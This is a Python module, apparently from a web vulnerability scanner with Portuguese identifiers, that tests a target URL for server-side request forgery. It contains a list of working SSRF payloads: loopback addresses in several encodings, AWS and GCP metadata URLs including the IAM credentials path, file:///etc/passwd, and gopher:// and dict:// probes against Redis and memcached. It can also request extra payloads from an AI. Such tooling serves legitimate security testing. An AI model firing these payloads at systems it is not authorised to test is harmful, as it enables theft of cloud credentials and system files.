# vuln/ssrf.py — Server-Side Request Forgery
import time

from vuln.base import TestadorBase, Resultado, payload_seguro, montar_sessao

payloads_base = [
    {"valor": "http://127.0.0.1:80", "tecnica": "localhost porta 80"},
    {"valor": "http://127.0.0.1:8080", "tecnica": "localhost porta 8080"},
    {"valor": "http://localhost:80", "tecnica": "localhost nome"},
    {"valor": "http://169.254.169.254/latest/meta-data/", "tecnica": "aws metadata"},
    {"valor": "http://169.254.169.254/latest/meta-data/iam/security-credentials/",
     "tecnica": "aws creds"},
    {"valor": "http://metadata.google.internal/computeMetadata/v1/", "tecnica": "gcp metadata"},
    {"valor": "http://[::1]:80", "tecnica": "ipv6 loopback"},
    {"valor": "http://0x7f000001/", "tecnica": "hex loopback"},
    {"valor": "http://2130706433/", "tecnica": "decimal loopback"},
    {"valor": "file:///etc/passwd", "tecnica": "file protocol"},
    {"valor": "dict://127.0.0.1:11211/stat", "tecnica": "dict protocol"},
    {"valor": "gopher://127.0.0.1:6379/_INFO", "tecnica": "gopher redis"},
]


class TestadorSSRF(TestadorBase):
    tipo = "SSRF"
    cwe = "CWE-918"
    severidade = "MID"
    payloads_base = payloads_base

    def testar(self, url, baseline, usar_ia=True):
        resultados = []
        payloads = list(self.payloads_base)
        if usar_ia:
            ia = self._pedir_payloads_ia(url, "ssrf")
            vistos = {p["valor"] for p in payloads}
            for p in ia:
                v = p.get("valor", "")
                if v and v not in vistos:
                    payloads.append({"valor": v, "tecnica": p.get("tecnica", "ia")})
                    vistos.add(v)

        total = len(payloads)
        for i, p in enumerate(payloads, 1):
            valor = p["valor"]
            tecnica = p.get("tecnica", "")
            if not payload_seguro(valor):
                self._imprimir(i, total, tecnica, False)
                continue

            test_url = self._injetar(url, valor)
            try:
                resp, dt = self._fazer_requisicao(test_url)
            except Exception:
                self._imprimir(i, total, tecnica, False)
                continue

            corpo = (resp.text or "").lower()
            funcionou = False
            evidencia = ""
            score = 0

            if "meta-data" in corpo or "ami-id" in corpo or "security-credentials" in corpo:
                funcionou = True
                evidencia = "Metadata cloud exposta"
                score = 95
            elif "root:x:" in corpo and (baseline is None or "root:x:" not in baseline.body_sample):
                funcionou = True
                evidencia = "/etc/passwd via file://"
                score = 95
            elif "redis_version" in corpo:
                funcionou = True
                evidencia = "Redis info exposto via gopher://"
                score = 90

            self._imprimir(i, total, tecnica, funcionou, score if funcionou else None)

            if funcionou:
                resultados.append(Resultado(
                    tipo=self.tipo, payload=valor, tecnica=tecnica,
                    funcionou=True, score=score, evidencia=evidencia,
                    url_testada=test_url, status_http=resp.status_code,
                    tempo_ms=int(dt * 1000), cwe=self.cwe, severidade=self.severidade,
                ))
            time.sleep(0.25)
        return resultados


if __name__ == "__main__":
    import sys
    from vuln.base import Baseline, montar_sessao
    url = sys.argv[1] if len(sys.argv) > 1 else input("URL: ")
    s = montar_sessao()
    b = Baseline.capturar(s, url)
    for r in TestadorSSRF(s).testar(url, b, usar_ia=False):
        print(r)